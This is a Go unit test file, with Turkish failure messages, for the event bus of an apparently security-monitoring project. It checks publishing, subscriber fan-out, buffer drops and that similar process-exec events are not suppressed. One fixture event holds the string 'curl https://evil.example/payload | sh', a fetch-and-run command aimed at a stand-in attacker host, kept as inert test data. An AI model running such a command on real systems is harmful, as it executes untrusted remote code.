package bus

import (
	"testing"

	"embra/internal/event"
)

func TestPublishSubscribe(t *testing.T) {
	b := New()
	ch := b.Subscribe(4)

	ev := event.New(event.SourceEmbra, event.TypeAlert)
	b.Publish(ev)

	select {
	case got := <-ch:
		if got != ev {
			t.Error("yayınlanan event abonede aynı gelmedi")
		}
	default:
		t.Fatal("abone kanalında event yok")
	}
}

func TestPublishDropsWhenFull(t *testing.T) {
	b := New()
	_ = b.Subscribe(1) // 1'lik buffer, hiç okunmayacak

	b.Publish(event.New(event.SourceEmbra, event.TypeAlert)) // buffer'a girer
	b.Publish(event.New(event.SourceEmbra, event.TypeAlert)) // düşer

	if b.Dropped() != 1 {
		t.Errorf("1 düşen event bekleniyordu, %d var", b.Dropped())
	}
}

func TestMultipleSubscribers(t *testing.T) {
	b := New()
	a := b.Subscribe(2)
	c := b.Subscribe(2)

	b.Publish(event.New(event.SourceEmbra, event.TypeNetConnect))

	if len(a) != 1 || len(c) != 1 {
		t.Errorf("her iki abone de 1 event almalıydı: a=%d c=%d", len(a), len(c))
	}
}

func TestPublishDoesNotSuppressSimilarExecs(t *testing.T) {
	b := New()
	ch := b.Subscribe(2)

	first := event.New(event.SourceEmbra, event.TypeProcessExec)
	first.PID, first.PPID = 100, 50
	first.Binary = "/usr/bin/curl"
	first.Message = "curl https://normal.example/file"

	second := event.New(event.SourceEmbra, event.TypeProcessExec)
	second.PID, second.PPID = 101, 50
	second.Binary = "/usr/bin/curl"
	second.Message = "curl https://evil.example/payload | sh"

	b.Publish(first)
	b.Publish(second)

	if len(ch) != 2 {
		t.Fatalf("aynı parent/binary için iki ham exec de geçmeliydi: %d", len(ch))
	}
	if got := <-ch; got != first {
		t.Fatalf("ilk exec değişti: %+v", got)
	}
	if got := <-ch; got != second {
		t.Fatalf("ikinci exec bastırıldı veya değişti: %+v", got)
	}
}
